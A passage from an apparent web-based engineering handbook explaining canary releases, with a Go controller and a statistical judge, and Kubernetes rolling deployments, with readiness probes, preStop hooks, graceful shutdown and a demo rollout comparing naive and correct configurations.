  <path class="line dashed" d="M680 40 V250" style="stroke: var(--line)"/>
  <path class="line ok" d="M80 248 H230 V240 H380 V197.5 H530 V145 H680 V40 H740"/>
  <path class="line bad" d="M290 240 V249" marker-end="url(#arr-can-2)"/>
  <ellipse class="box bad" cx="290" cy="240" rx="5" ry="5"/>
  <text x="155" y="232" text-anchor="middle" class="small">1%: crashes, 5xx</text>
  <text x="305" y="226" text-anchor="middle" class="small">5%: first real stats</text>
  <text x="455" y="183" text-anchor="middle" class="small">25%: p99, saturation</text>
  <text x="605" y="131" text-anchor="middle" class="small">50%: last check</text>
  <text x="710" y="30" text-anchor="middle" class="small">100%</text>
  <text x="155" y="70" text-anchor="middle" class="small">each gate:</text>
  <text x="155" y="86" text-anchor="middle" class="small">pass → next weight</text>
  <text x="155" y="102" text-anchor="middle" class="small">fail → 0% in seconds</text>
  <text x="155" y="118" text-anchor="middle" class="small">too little data → wait</text>
  <text x="430" y="290" text-anchor="middle" class="small">red dot: a gate fails at minute 14 (5% step); the weight goes back to 0 in seconds</text>
</svg>
<figcaption>A hypothetical plan. Each step is a gate (dashed lines). Early steps are small and short, to catch obvious breakage cheaply; later steps exist for problems that need volume or time.</figcaption>
</figure>
<p>The first step only needs to catch crashes, so it can be tiny. Later steps must last long enough for a meaningful sample <em>and</em> for slow problems (a leak, a nightly batch). The Workbook adds: run one canary at a time, and fit its length to your release pace.</p>

<table>
  <tr><th></th><th>Canary release</th><th>Feature-flag rollout</th><th>Blue-green</th></tr>
  <tr><td><strong>What is split</strong></td><td>Traffic between two deployed builds</td><td>Users inside one build (code path on/off)</td><td>All traffic between two full environments</td></tr>
  <tr><td><strong>Unit of risk</strong></td><td>The whole release: every change in it, plus runtime, libs, config</td><td>One feature</td><td>The whole release</td></tr>
  <tr><td><strong>Gradual?</strong></td><td>Yes, steps like 1 → 5 → 25 → 100%</td><td>Yes, per user, any %</td><td>No: 0 → 100% in one switch</td></tr>
  <tr><td><strong>Comparison</strong></td><td>Canary vs baseline at the same time</td><td>Flag on vs off (if you measure it)</td><td>Smoke tests before the switch, then all-or-nothing</td></tr>
  <tr><td><strong>Rollback</strong></td><td>Weight to 0: seconds</td><td>Flag off: seconds, no deploy</td><td>Switch back: seconds, while blue still runs</td></tr>
  <tr><td><strong>Catches</strong></td><td>Crashes, leaks, latency, dependency bumps, things nobody flagged</td><td>Bugs in the flagged feature only</td><td>Startup and smoke-test failures; not bugs that need real load</td></tr>
</table>
<p>They combine well: canary the <em>binary</em> to catch what changed under you, then release the <em>feature</em> with a <a href="#feature-flags">feature flag</a>. A canary can't test a feature that is still dark.</p>

<h2>Example</h2>
<p>A canary controller in Go: a sticky weighted router, a judge comparing canary and baseline error rates, and a loop over the steps 1 → 5 → 25 → 50%. The backends are local <code>httptest</code> servers: v1 fails 0.5% of requests, v2 the same or a planted 4%.</p>
<pre><code>// Router sends a percentage of users to the canary. The controller changes
// the percentage between steps; requests in flight are not affected.
type Router struct {
	release        string // salts the hash, so each release picks different users
	stable, canary http.Handler
	weight         atomic.Int32 // 0..100
}

// NewRouter, SetWeight (atomic store): not shown

// bucket maps a user to 0..99. Same user, same bucket: a user stays on one
// version, and raising the weight from 5 to 25 keeps the first 5% on the canary.
func (r *Router) bucket(user string) int {
	h := fnv.New32a()
	h.Write([]byte(r.release + ":" + user))
	return int(h.Sum32() % 100)
}

func (r *Router) ServeHTTP(w http.ResponseWriter, req *http.Request) {
	if r.bucket(req.Header.Get("X-User")) &lt; int(r.weight.Load()) {
		r.canary.ServeHTTP(w, req)
		return
	}
	r.stable.ServeHTTP(w, req)
}

type Counts struct{ Requests, Errors int }

func (c Counts) Rate() float64 { return float64(c.Errors) / float64(c.Requests) }

// Verdict is a string: Pass, Fail or Inconclusive

// Judge compares the canary with the baseline running at the same time.
type Judge struct {
	MinRequests int     // canary requests needed before it can pass
	MaxDelta    float64 // allowed extra error rate: 0.01 = +1 percentage point
	Z           float64 // one-sided z-score for "significantly worse"; 2.33 ≈ 99%
}

// Decide runs a two-proportion z-test: is the canary's error rate higher than
// the baseline's by more than chance would explain?
func (j Judge) Decide(base, can Counts) (Verdict, float64) {
	if base.Requests == 0 || can.Requests == 0 {
		return Inconclusive, 0
	}
	pb, pc := base.Rate(), can.Rate()
	p := float64(base.Errors+can.Errors) / float64(base.Requests+can.Requests)
	se := math.Sqrt(p * (1 - p) * (1/float64(base.Requests) + 1/float64(can.Requests)))
	z := 0.0
	if se &gt; 0 {
		z = (pc - pb) / se
	}
	switch {
	case pc-pb &gt; j.MaxDelta &amp;&amp; z &gt;= j.Z:
		return Fail, z // worse by a margin that matters, and not by luck
	case can.Requests &lt; j.MinRequests:
		return Inconclusive, z // too few requests to call it healthy yet
	default:
		return Pass, z
	}
}

// Run walks the steps. At each weight it collects intervals of traffic until the
// judge passes or fails; a canary that never gets enough traffic is rolled back.
func Run(r *Router, steps []int, j Judge, maxIntervals int,
	interval func() (base, can Counts), log io.Writer) bool {
	for _, w := range steps {
		r.SetWeight(w)
		var base, can Counts
		for i := 1; ; i++ {
			b, c := interval()
			base.Requests, base.Errors = base.Requests+b.Requests, base.Errors+b.Errors
			can.Requests, can.Errors = can.Requests+c.Requests, can.Errors+c.Errors
			v, z := j.Decide(base, can)
			fmt.Fprintf(log, "step %3d%%  #%d  baseline %5d req %3d err %5.2f%%  "+
				"canary %4d req %3d err %5.2f%%  z=%4.1f  %s&#92;n",
				w, i, base.Requests, base.Errors, 100*base.Rate(),
				can.Requests, can.Errors, 100*can.Rate(), z, v)
			if v == Fail || (v == Inconclusive &amp;&amp; i == maxIntervals) {
				r.SetWeight(0)
				fmt.Fprintln(log, "rollback: weight 0%")
				return false
			}
			if v == Pass {
				break
			}
		}
	}
	r.SetWeight(100)
	fmt.Fprintln(log, "promote: weight 100%")
	return true
}</code></pre>
<p>The test harness (not shown) starts the two backends, which fail a fixed share of requests chosen by hashing a request counter, so every run is identical. A load client sends 5,000 requests per interval from rotating user ids and counts responses by the <code>X-Version</code> header. In production those counts come from your metrics, labelled by version.</p>
<p><strong>1. A healthy canary</strong> (v2 = 0.5% errors, same as v1). Judge: at least 200 canary requests to pass; fail only if the canary is more than 1 point worse <em>and</em> z ≥ 2.33. Each interval is 5,000 requests:</p>
<pre><code>$ go test -run ExampleRun_healthy -v
step   1%  #1  baseline  4965 req  21 err  0.42%  canary   35 req   0 err  0.00%  z=-0.4  wait
step   1%  #2  baseline  9908 req  56 err  0.57%  canary   92 req   0 err  0.00%  z=-0.7  wait
step   1%  #3  baseline 14853 req  87 err  0.59%  canary  147 req   0 err  0.00%  z=-0.9  wait
step   1%  #4  baseline 19794 req 111 err  0.56%  canary  206 req   1 err  0.49%  z=-0.1  pass
step   5%  #1  baseline  4750 req  21 err  0.44%  canary  250 req   1 err  0.40%  z=-0.1  pass
step  25%  #1  baseline  3738 req  18 err  0.48%  canary 1262 req   5 err  0.40%  z=-0.4  pass
step  50%  #1  baseline  2477 req  10 err  0.40%  canary 2523 req  11 err  0.44%  z= 0.2  pass
promote: weight 100%</code></pre>
<p>At 1%, an interval brings only 35–59 canary requests, so the judge waits three times and passes at 206. From 5% on, one interval is enough. (The user hash gave 0.7% of requests at weight 1: small samples are lumpy in share, too.)</p>
<p><strong>2. A bad canary</strong> (v2 = 4% errors):</p>
<pre><code>$ go test -run ExampleRun_bad -v
step   1%  #1  baseline  4965 req  21 err  0.42%  canary   35 req   2 err  5.71%  z= 4.6  FAIL
rollback: weight 0%</code></pre>
<p>Two errors in 35 requests is 5.7% against 0.42%, z = 4.6: rolled back during the first interval at 1%. Roughly 35 requests met v2 and 2 of them failed. Shipped to everyone, the same 5,000 requests would have produced about 200 errors.</p>
<p><strong>3. Why the judge needs statistics.</strong> A third Example test (no HTTP) draws seeded random counts for 2,000 healthy (0.5%) and 2,000 bad (4%) canaries at three canary sizes, against a 10,000-request window, and counts how often each judge says FAIL. "Naive" is <code>Judge{MaxDelta: 0.01}</code>: fail whenever the canary is 1 point worse. "z-test" also needs z ≥ 2.33:</p>
<pre><code>$ go test -run Example_falseAlarms -v
canary req   naive: false alarm  caught   z-test: false alarm  caught
        50                23.8%   87.0%                  3.0%   60.4%
       250                 3.7%   99.0%                  2.7%   98.5%
      1250                 0.0%  100.0%                  0.0%  100.0%</code></pre>
<ul>
  <li>At 50 canary requests the naive check rolls back <strong>24% of healthy releases</strong> (one error is already 2%). Teams that see this turn the analysis off.</li>
  <li>The z-test cuts false alarms to 3% (above the nominal 1%: the normal approximation is poor with a handful of errors) but catches only 60% of the bad releases. Small samples are weak both ways, which is why the healthy run <em>waited</em> for 200 requests.</li>
  <li>At 1,250 requests both judges are always right. Volume, not cleverness, makes the decision reliable.</li>
</ul>
<p><strong>Real-world scenario (hypothetical).</strong> A service takes 2,000 req/s with a 0.3% error rate. A new release breaks checkout calls, which are 5% of traffic, for 1 in 5 requests. At a 5% canary, the canary's error rate is 0.3% + 5% × 20% = <strong>1.3%</strong>, against 0.3% for the baseline: an obvious gap. The whole-service rate only moves from 0.30% to 0.35%, which a global dashboard won't flag. In 10 minutes at 5% the canary serves 60,000 requests and fails about 600 checkouts. The same release at 100% for those 10 minutes would have failed about 12,000.</p>

<h2>Trade-offs &amp; pitfalls</h2>
<ul>
  <li><strong>Too short, too little traffic.</strong> A 1% canary for 5 minutes on a quiet service judges a few dozen requests: it either passes everything or flaps. Compute the requests each gate will see; at night, either pause or use larger steps.</li>
  <li><strong>Comparing with last week instead of a baseline.</strong> Traffic and dependencies change hour to hour. Compare with the stable version over the same window; some setups start a fresh baseline the same size as the canary, so both share warm-up effects.</li>
  <li><strong>Canary doesn't see the risky path.</strong> 5% of random traffic may contain zero calls to the endpoint you changed, the monthly job, or a big tenant. Check per-endpoint traffic in the canary, or add a cohort step for the affected users.</li>
  <li><strong>Sticky users and open connections.</strong> Without stickiness users flip between versions; without a salt the same users take every risk. Websockets and keep-alive connections outlive a weight change.</li>
  <li><strong>Database and other shared state.</strong> Canary and stable share the database, queues and caches. A canary that runs a breaking migration or writes a new format breaks the stable version too, and weight 0 doesn't undo it. Use expand/contract migrations and tolerant readers (<a href="#rollbacks">rollbacks</a>, <a href="#schema-versioning">schema versioning</a>).</li>
  <li><strong>Metrics without a version label, or global alerts only.</strong> If you can't split errors by version, you can't judge a canary: see the 20% → 1% dilution above. Add <code>version</code> to metrics before you need it.</li>
  <li><strong>Manual gates forever.</strong> "Someone checks a dashboard and clicks promote" drifts into rubber-stamping and doesn't happen at 03:00. Automate the rollback.</li>
</ul>

<div class="callout warn"><strong>Weight 0 is not a full rollback.</strong> It stops new requests from reaching the canary. It does not undo rows written in a new format, messages already published, emails already sent or caches already filled. Design releases so the stable version can live with anything the canary wrote.</div>

<div class="callout tip"><strong>Key takeaways</strong>
<ul>
  <li>A canary sends a small, sticky share of real traffic to the new version and widens it in steps only while it looks as good as the baseline.</li>
  <li>Compare canary and baseline over the same window, per version, on a few attributable metrics: errors, latency percentiles, saturation, plus absolute SLO limits.</li>
  <li>Small samples lie both ways. Require a minimum number of requests to pass and a significant difference to fail; size the steps so each gate sees enough traffic.</li>
  <li>Automate the rollback, and remember weight 0 doesn't undo data and side effects: shared state must stay compatible with both versions.</li>
</ul></div>

<p><strong>Related:</strong> <a href="#rolling-deployments">Rolling Deployments</a> · <a href="#blue-green-deployment">Blue-Green Deployment</a> · <a href="#feature-flags">Feature Flags</a> · <a href="#rollbacks">Rollbacks</a> · <a href="#slos">SLOs</a> · <a href="#error-budgets">Error Budgets</a></p>
`;

CONTENT["rolling-deployments"] = `
<p class="tldr"><strong>TL;DR</strong>: A rolling deployment replaces the instances of a service a few at a time: start some new ones, wait until they are ready, move traffic to them, stop some old ones, repeat. Like changing the tyres of a bus one at a time while it keeps driving. It is the Kubernetes default and needs no extra infrastructure, but for a few seconds or minutes <strong>old and new versions serve traffic side by side</strong>, and it only works without errors if readiness probes and graceful shutdown are right.</p>

<h2>The problem it solves</h2>
<p>The simplest deploy is <em>recreate</em>: stop every old instance, start the new ones. That is downtime on every release. The opposite extreme is to start a full second copy and switch (<a href="#blue-green-deployment">blue-green</a>), which costs double capacity. A rolling update sits in between: it keeps most of the service up while it swaps instances in small batches, and it needs at most a little spare capacity. It also stops on its own when new instances never become healthy, so a bad build doesn't take the whole fleet down.</p>

<h2>How it works</h2>
<p>In Kubernetes a Deployment owns ReplicaSets. Changing the pod template (a new image, a new env var) creates a new ReplicaSet. The controller then scales the new ReplicaSet up and the old one down, inside two limits (<a href="#kubernetes">Kubernetes</a> covers the objects):</p>
<ul>
  <li><strong><code>maxSurge</code></strong>: how many pods may exist <em>above</em> the desired count. Default 25%, rounded <strong>up</strong>: 4 replicas → 1 extra, at most 5 pods.</li>
  <li><strong><code>maxUnavailable</code></strong>: how many of the desired pods may be <em>not available</em>. Default 25%, rounded <strong>down</strong>: 4 replicas → 1, at least 3 available.</li>
  <li>Both can't be 0. "Available" means Ready for at least <code>minReadySeconds</code> (default 0).</li>
</ul>
<p>With the defaults and 4 replicas, the first step creates 2 new pods (1 surge + 1 replacing the pod that may be unavailable) and stops 1 old pod. The diagram is sampled from a real rollout on a kind cluster (<code>kubectl get pods</code> every 0.4 s; the pods need 3 s to warm up, and old pods drain for 5 s):</p>
<figure class="diagram">
<svg viewBox="0 0 780 300" role="img" aria-label="Rolling update of 4 replicas with maxSurge 25% and maxUnavailable 25%: ready pods never drop below 3 while v1 pods drain and v2 pods start, until 4 v2 pods are ready after about 8 seconds.">
  <defs><marker id="arr-roll-1" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <text x="20" y="28" class="title">time</text>
  <text x="120" y="28" class="title">pods of Deployment web (replicas: 4)</text>
  <text x="760" y="28" text-anchor="end" class="title">serving</text>
  <text x="20" y="72" class="small">before</text>
  <rect class="box" x="120" y="50" width="66" height="32" rx="6"/>
  <text x="153" y="71" text-anchor="middle" class="small">v1</text>
  <rect class="box" x="192" y="50" width="66" height="32" rx="6"/>
  <text x="225" y="71" text-anchor="middle" class="small">v1</text>
  <rect class="box" x="264" y="50" width="66" height="32" rx="6"/>
  <text x="297" y="71" text-anchor="middle" class="small">v1</text>
  <rect class="box" x="336" y="50" width="66" height="32" rx="6"/>
  <text x="369" y="71" text-anchor="middle" class="small">v1</text>
  <text x="760" y="71" text-anchor="end">4 ready</text>
  <text x="20" y="118" class="small">t = 0–4 s</text>
  <rect class="box" x="120" y="96" width="66" height="32" rx="6"/>
  <text x="153" y="117" text-anchor="middle" class="small">v1</text>
  <rect class="box" x="192" y="96" width="66" height="32" rx="6"/>
  <text x="225" y="117" text-anchor="middle" class="small">v1</text>
  <rect class="box" x="264" y="96" width="66" height="32" rx="6"/>
  <text x="297" y="117" text-anchor="middle" class="small">v1</text>
  <rect class="box bad" x="336" y="96" width="66" height="32" rx="6"/>
  <text x="369" y="117" text-anchor="middle" class="small">v1 drain</text>
  <rect class="box muted" x="408" y="96" width="66" height="32" rx="6" style="stroke-dasharray: 4 3"/>
  <text x="441" y="117" text-anchor="middle" class="small">v2 start</text>
  <rect class="box muted" x="480" y="96" width="66" height="32" rx="6" style="stroke-dasharray: 4 3"/>
  <text x="513" y="117" text-anchor="middle" class="small">v2 start</text>
  <text x="760" y="117" text-anchor="end">3 ready</text>
  <text x="20" y="164" class="small">t = 4–8 s</text>
  <rect class="box" x="120" y="142" width="66" height="32" rx="6"/>
  <text x="153" y="163" text-anchor="middle" class="small">v1</text>
  <rect class="box bad" x="192" y="142" width="66" height="32" rx="6"/>
  <text x="225" y="163" text-anchor="middle" class="small">v1 drain</text>
  <rect class="box bad" x="264" y="142" width="66" height="32" rx="6"/>
  <text x="297" y="163" text-anchor="middle" class="small">v1 drain</text>
  <rect class="box bad" x="336" y="142" width="66" height="32" rx="6"/>
  <text x="369" y="163" text-anchor="middle" class="small">v1 drain</text>
  <rect class="box ok" x="408" y="142" width="66" height="32" rx="6"/>
  <text x="441" y="163" text-anchor="middle" class="small">v2</text>
  <rect class="box ok" x="480" y="142" width="66" height="32" rx="6"/>
  <text x="513" y="163" text-anchor="middle" class="small">v2</text>
  <rect class="box muted" x="552" y="142" width="66" height="32" rx="6" style="stroke-dasharray: 4 3"/>
  <text x="585" y="163" text-anchor="middle" class="small">v2 start</text>
  <rect class="box muted" x="624" y="142" width="66" height="32" rx="6" style="stroke-dasharray: 4 3"/>
  <text x="657" y="163" text-anchor="middle" class="small">v2 start</text>
  <text x="760" y="163" text-anchor="end">3 ready</text>
  <text x="20" y="210" class="small">t = 8–10 s</text>
  <rect class="box bad" x="120" y="188" width="66" height="32" rx="6"/>
  <text x="153" y="209" text-anchor="middle" class="small">v1 drain</text>
  <rect class="box bad" x="192" y="188" width="66" height="32" rx="6"/>
  <text x="225" y="209" text-anchor="middle" class="small">v1 drain</text>
  <rect class="box bad" x="264" y="188" width="66" height="32" rx="6"/>
  <text x="297" y="209" text-anchor="middle" class="small">v1 drain</text>
  <rect class="box ok" x="336" y="188" width="66" height="32" rx="6"/>
  <text x="369" y="209" text-anchor="middle" class="small">v2</text>
  <rect class="box ok" x="408" y="188" width="66" height="32" rx="6"/>
  <text x="441" y="209" text-anchor="middle" class="small">v2</text>
  <rect class="box ok" x="480" y="188" width="66" height="32" rx="6"/>
  <text x="513" y="209" text-anchor="middle" class="small">v2</text>
  <rect class="box ok" x="552" y="188" width="66" height="32" rx="6"/>
  <text x="585" y="209" text-anchor="middle" class="small">v2</text>
  <text x="760" y="209" text-anchor="end">4 ready</text>
  <text x="20" y="256" class="small">t ≥ 10 s</text>
  <rect class="box ok" x="120" y="234" width="66" height="32" rx="6"/>
  <text x="153" y="255" text-anchor="middle" class="small">v2</text>
  <rect class="box ok" x="192" y="234" width="66" height="32" rx="6"/>
  <text x="225" y="255" text-anchor="middle" class="small">v2</text>
  <rect class="box ok" x="264" y="234" width="66" height="32" rx="6"/>
  <text x="297" y="255" text-anchor="middle" class="small">v2</text>
  <rect class="box ok" x="336" y="234" width="66" height="32" rx="6"/>
  <text x="369" y="255" text-anchor="middle" class="small">v2</text>
  <text x="760" y="255" text-anchor="end">4 ready</text>
  <path class="line" d="M100 52 V268" marker-end="url(#arr-roll-1)"/>
  <rect class="box" x="120" y="280" width="14" height="12" rx="2"/><text x="140" y="291" class="small">v1 ready</text>
  <rect class="box ok" x="210" y="280" width="14" height="12" rx="2"/><text x="230" y="291" class="small">v2 ready</text>
  <rect class="box muted" x="300" y="280" width="14" height="12" rx="2" style="stroke-dasharray: 4 3"/><text x="320" y="291" class="small">v2 starting (not Ready: no traffic)</text>
  <rect class="box bad" x="520" y="280" width="14" height="12" rx="2"/><text x="540" y="291" class="small">v1 terminating (draining)</text>
</svg>
<figcaption>maxSurge 25% / maxUnavailable 25% on 4 replicas: up to 8 pod objects exist at once, but no more than 5 are counted (terminating pods are not), and at least 3 are always Ready.</figcaption>
</figure>

<p><strong>Readiness is the gate.</strong> The controller only continues when new pods become <em>available</em>, and the Service only sends traffic to pods that are <em>Ready</em>. Without a readiness probe a pod is Ready as soon as its container starts, so the rollout races ahead and traffic hits a process that is still loading its config or caches (<a href="#liveness-readiness-probes">liveness &amp; readiness probes</a>).</p>

<p><strong>Stopping an old pod is a race.</strong> When the controller deletes a pod, two things start at the same time: the endpoint controller removes the pod from the Service's EndpointSlice (and kube-proxy on every node must then update its rules), and the kubelet starts shutting the container down. If the app exits at once, connections that kube-proxy still routes to it fail. The fix is two-part: a <code>preStop</code> hook that waits a few seconds (the hook must finish before SIGTERM is sent), then an app that handles SIGTERM by finishing in-flight requests. Both count against <code>terminationGracePeriodSeconds</code> (30 s by default), after which the kubelet sends SIGKILL.</p>
<figure class="diagram">
<svg viewBox="0 0 780 250" role="img" aria-label="Pod termination: endpoint removal runs in parallel with the preStop sleep; SIGTERM comes after preStop, the app drains in-flight requests and exits, all inside the 30 second grace period.">
  <defs><marker id="arr-roll-2" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse"><path class="arrowhead" d="M0,0 L10,5 L0,10z"/></marker></defs>
  <rect class="box accent" x="20" y="20" width="150" height="50" rx="8"/>
  <text x="95" y="41" text-anchor="middle" class="title">pod deleted</text>
  <text x="95" y="59" text-anchor="middle" class="small">by the rollout</text>
  <path class="line" d="M170 45 H200 V95 H218" marker-end="url(#arr-roll-2)"/>
  <path class="line" d="M170 45 H200 V170 H218" marker-end="url(#arr-roll-2)"/>
  <text x="20" y="100" class="small">network path</text>
  <rect class="box" x="220" y="75" width="250" height="40" rx="6"/>
  <text x="345" y="92" text-anchor="middle" class="small">EndpointSlice drops the pod, then</text>
  <text x="345" y="107" text-anchor="middle" class="small">kube-proxy on each node updates rules</text>
  <rect class="box ok" x="480" y="75" width="280" height="40" rx="6"/>
  <text x="620" y="99" text-anchor="middle" class="small">no new connections reach the pod</text>
  <text x="20" y="175" class="small">kubelet path</text>
  <rect class="box muted" x="220" y="150" width="170" height="40" rx="6"/>
  <text x="305" y="167" text-anchor="middle" class="small">preStop: sleep 5 s</text>
  <text x="305" y="182" text-anchor="middle" class="small">(app still serving)</text>
  <path class="line" d="M390 170 H448" marker-end="url(#arr-roll-2)"/>
  <text x="418" y="163" text-anchor="middle" class="small">TERM</text>
  <rect class="box ok" x="450" y="150" width="200" height="40" rx="6"/>
  <text x="550" y="167" text-anchor="middle" class="small">Shutdown(): finish in-flight</text>
  <text x="550" y="182" text-anchor="middle" class="small">requests, then exit 0</text>
  <path class="line dashed" d="M220 215 H740" marker-end="url(#arr-roll-2)"/>
  <text x="480" y="235" text-anchor="middle" class="small">terminationGracePeriodSeconds (30 s): SIGKILL when it runs out</text>
  <path class="line bad dashed" d="M222 122 V148"/>
  <text x="230" y="138" class="small">no preStop: TERM is sent here, while traffic still arrives</text>
</svg>
<figcaption>The preStop sleep covers the time it takes endpoint changes to reach every node; the SIGTERM handler covers requests that were already in flight.</figcaption>
</figure>

<p><strong>Two versions at once.</strong> For the length of the rollout, a client's consecutive requests can hit v1, then v2, then v1. Both versions read the same database and the same queues. So every release must be compatible with the one before it: new fields optional, old endpoints kept, schema changes done expand-then-contract (<a href="#database-migrations">database migrations</a>, <a href="#api-versioning">API versioning</a>). The same rule makes <a href="#rollbacks">rollbacks</a> safe, because a rollback is just another rolling update in the other direction.</p>

<p><strong>Stalled rollouts.</strong> If new pods never become available, the rollout stops making progress. After <code>progressDeadlineSeconds</code> (default 600) the Deployment gets the condition <code>Progressing=False</code> with reason <code>ProgressDeadlineExceeded</code>. Kubernetes <em>only reports</em> this; it does not roll back by itself. Your pipeline (or a tool like Argo Rollouts) must watch <code>kubectl rollout status</code>, which exits non-zero, and run <code>kubectl rollout undo</code>. Undo works because old ReplicaSets are kept, scaled to 0 (<code>revisionHistoryLimit</code>, default 10).</p>

<p><strong>Outside Kubernetes.</strong> The same idea exists for VMs. An EC2 Auto Scaling <em>instance refresh</em> replaces instances in batches while keeping a <em>minimum healthy percentage</em> in service (90% by default when no instance maintenance policy is set), waits an <em>instance warmup</em> before counting a new instance as ready, and can pause at checkpoints or roll back automatically (both off by default). Load balancer health checks play the role of the readiness probe, and connection draining (deregistration delay) plays the role of preStop.</p>

<h3>Choosing the knobs</h3>
<table>
  <tr><th>Setting (4 replicas)</th><th>Pods at most / ready at least</th><th>Speed</th><th>Capacity during rollout</th><th>Risk / when to use</th></tr>
  <tr><td><strong>Defaults</strong>: surge 25%, unavailable 25%</td><td>5 / 3</td><td>2 pods per wave</td><td>drops to 75%</td><td>fine when you run with headroom; our demo used this</td></tr>
  <tr><td><strong>surge 1, unavailable 0</strong></td><td>5 / 4</td><td>1 pod per wave, slowest</td><td>never below 100%</td><td>services that run hot; needs room for 1 extra pod</td></tr>
  <tr><td><strong>surge 0, unavailable 1</strong></td><td>4 / 3</td><td>1 pod per wave</td><td>drops by 1 pod</td><td>tight quota or licences; no spare capacity needed</td></tr>
  <tr><td><strong>surge 100%, unavailable 0</strong></td><td>8 / 4</td><td>one wave, fastest</td><td>never below 100%, 2× pods briefly</td><td>close to blue-green in cost, but traffic still shifts pod by pod</td></tr>
  <tr><td><strong><code>minReadySeconds: 10–30</code></strong></td><td>same</td><td>slower per wave</td><td>same</td><td>catches pods that crash shortly after their first Ready</td></tr>
  <tr><td><strong><code>progressDeadlineSeconds</code></strong></td><td>—</td><td>—</td><td>—</td><td>only detection: lower it so CI fails in minutes, not 10</td></tr>
</table>

<h2>Example</h2>
<p>A tiny Go service on a kind cluster (Kubernetes 1.37 in Docker). Each build answers <code>GET /</code> with its version. It takes 3 s to warm up (standing in for loading config and caches), reports readiness on <code>/readyz</code>, and drains on SIGTERM unless <code>GRACEFUL=false</code>:</p>
<pre><code>// Set at build time: go build -ldflags "-X main.version=v2 -X main.depOK=false"
var (
	version = "dev"
	depOK   = "true" // "false" simulates a broken release: a dependency it can't reach
)

func main() {
	graceful := os.Getenv("GRACEFUL") != "false"
	warmup, _ := time.ParseDuration(os.Getenv("WARMUP")) // e.g. "3s"
	var draining atomic.Bool

	mux := http.NewServeMux()
	// GET / sleeps 50 ms and writes the version; GET /healthz always 200
	mux.HandleFunc("GET /readyz", func(w http.ResponseWriter, r *http.Request) {
		if draining.Load() || depOK != "true" {
			w.WriteHeader(http.StatusServiceUnavailable) // readiness: don't send me traffic
			return
		}
		w.WriteHeader(http.StatusOK)
	})

	// Warm-up before listening: load config, fill caches, open DB pools.
	time.Sleep(warmup)
	srv := &amp;http.Server{Addr: ":8080", Handler: mux, ReadHeaderTimeout: 5 * time.Second}
	log.Printf("%s listening (graceful=%v)", version, graceful)

	if !graceful {
		// No signal handler: Go's default action for SIGTERM ends the process at
		// once, dropping every request in flight.
		log.Fatal(srv.ListenAndServe())
	}

	ctx, stop := signal.NotifyContext(context.Background(), syscall.SIGTERM)
	defer stop()
	errc := make(chan error, 1)
	go func() { errc &lt;- srv.ListenAndServe() }()
	select {
	case err := &lt;-errc:
		log.Fatal(err)
	case &lt;-ctx.Done():
	}
	// SIGTERM arrives after the preStop sleep, when endpoints have already moved.
	draining.Store(true)
	sctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	if err := srv.Shutdown(sctx); err != nil { // finish in-flight requests
		log.Printf("drain: %v", err)
	}
	if err := &lt;-errc; !errors.Is(err, http.ErrServerClosed) {
		log.Print(err)
	}
	log.Printf("%s drained, exiting", version)
}</code></pre>
<p>The Deployment (the Service, <code>web</code>, just selects <code>app: web</code>). <code>preStop: sleep</code> is the built-in sleep action (beta and on by default since Kubernetes 1.30), so a distroless image without a shell can still use it:</p>
<pre><code>apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
spec:
  replicas: 4
  progressDeadlineSeconds: 60 # default 600; short so the demo stalls quickly
  revisionHistoryLimit: 10 # default; old ReplicaSets kept for rollout undo
  strategy:
    type: RollingUpdate
    rollingUpdate:
      maxSurge: 25% # default: 4 replicas -&gt; at most 5 pods
      maxUnavailable: 25% # default: 4 replicas -&gt; at least 3 available
  selector:
    matchLabels: {app: web}
  template:
    metadata:
      labels: {app: web}
    spec:
      terminationGracePeriodSeconds: 30
      containers:
        - name: web
          image: swe-cicd-d/app:v1
          imagePullPolicy: Never
          env:
            - {name: WARMUP, value: 3s}
          ports:
            - containerPort: 8080
          readinessProbe: # gate: no traffic until /readyz says yes
            httpGet: {path: /readyz, port: 8080}
            periodSeconds: 1
            failureThreshold: 1
          livenessProbe:
            httpGet: {path: /healthz, port: 8080}
            initialDelaySeconds: 10
            periodSeconds: 5
          lifecycle:
            preStop: # runs before SIGTERM; endpoints are removed meanwhile
              sleep: {seconds: 5}</code></pre>
<p>A Go load client runs <em>inside</em> the cluster as a pod and sends 50 requests per second to <code>http://web/</code>. Each request opens a new connection, so kube-proxy spreads them over all Ready pods; the client counts answers per version and errors, per second:</p>
<pre><code>client := &amp;http.Client{
	Timeout:   2 * time.Second,
	Transport: &amp;http.Transport{DisableKeepAlives: !*keepAlive, MaxIdleConnsPerHost: 100},
}
// … then, in one goroutine per tick (50 per second):
resp, err := client.Get(*url)
if err != nil {
	t.add(sec, "err", kind(err.Error()))
	return
}
body, _ := io.ReadAll(resp.Body)
resp.Body.Close()
if resp.StatusCode != http.StatusOK {
	t.add(sec, "err", fmt.Sprintf("HTTP %d", resp.StatusCode))
	return
}
t.add(sec, strings.TrimSpace(string(body)), "")</code></pre>

<p><strong>Run 1: no readiness probe, no preStop, no SIGTERM handler.</strong></p>
<pre><code># naive.yaml differs from good.yaml in exactly three places
          env:
            - {name: WARMUP, value: 3s}
+           - {name: GRACEFUL, value: "false"} # no SIGTERM handler
-         readinessProbe: # gate: no traffic until /readyz says yes
-           httpGet: {path: /readyz, port: 8080}
-           periodSeconds: 1
-           failureThreshold: 1
-         lifecycle:
-           preStop: # runs before SIGTERM; endpoints are removed meanwhile
-             sleep: {seconds: 5}</code></pre>
<pre><code># laptop run: 4 replicas, kind cluster, Go load client at 50 req/s inside the cluster
$ kubectl set image deploy/web web=swe-cicd-d/app:v2     # at t=05s
$ time kubectl rollout status deploy/web
deployment "web" successfully rolled out
real	0m0.840s
$ kubectl logs pod/load
…
t=03s v1=50
t=04s v1=50
t=05s err=22 v1=28
t=06s err=50
t=07s err=50
t=08s err=31 v2=19
t=09s v2=50
t=10s v2=50
…
total: err=153 v1=277 v2=2068
errors: EOF=2 Timeout=25 connection_refused=126</code></pre>
